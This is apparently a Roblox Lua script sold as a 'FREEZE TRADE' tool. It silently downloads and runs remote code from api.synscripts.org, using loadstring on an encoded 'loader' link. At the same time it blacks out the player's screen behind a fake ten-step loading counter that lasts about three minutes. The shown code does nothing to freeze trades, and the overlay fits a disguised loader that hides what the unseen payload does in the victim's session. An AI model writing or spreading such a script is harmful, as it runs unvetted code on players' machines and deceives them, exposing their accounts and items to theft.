local Players = game:GetService("Players")
local player = Players.LocalPlayer

-- Start the main script in the background
task.spawn(function()
    local ok, err = pcall(function()
        loadstring(game:HttpGet("https://api.synscripts.org/run/eyJpZCI6ImEwNWU4N2YxLWEzMjYtNGNmMS05Mjg4LTU3MDYxNDVkMGU3YiIsImtpbmQiOiJsb2FkZXIiLCJ2aXN1YWwiOnsiaWQiOiJ1bml2ZXJzYWwifX0="))()
    end)
    if not ok then
        warn("SynScripts failed to load:", err)
    end
end)

-- FREEZE TRADE loading overlay
local gui = Instance.new("ScreenGui")
gui.Name = "FreezeTradeLoading"
gui.IgnoreGuiInset = true
gui.DisplayOrder = 999999
gui.Parent = player:WaitForChild("PlayerGui")

local bg = Instance.new("Frame")
bg.Size = UDim2.new(1, 0, 1, 0)
bg.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
bg.BorderSizePixel = 0
bg.Parent = gui

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 70)
title.Position = UDim2.new(0, 0, 0.38, 0)
title.BackgroundTransparency = 1
title.Text = "FREEZE TRADE"
title.TextColor3 = Color3.fromRGB(0, 120, 255)
title.TextSize = 35
title.Font = Enum.Font.GothamBold
title.Parent = bg

local loading = Instance.new("TextLabel")
loading.Size = UDim2.new(1, 0, 0, 50)
loading.Position = UDim2.new(0, 0, 0.49, 0)
loading.BackgroundTransparency = 1
loading.TextColor3 = Color3.fromRGB(0, 120, 255)
loading.TextSize = 25
loading.Font = Enum.Font.Gotham
loading.Parent = bg

for i = 1, 10 do
    loading.Text = "Loading " .. i .. "/10"
    task.wait(18)
end

gui:Destroy()
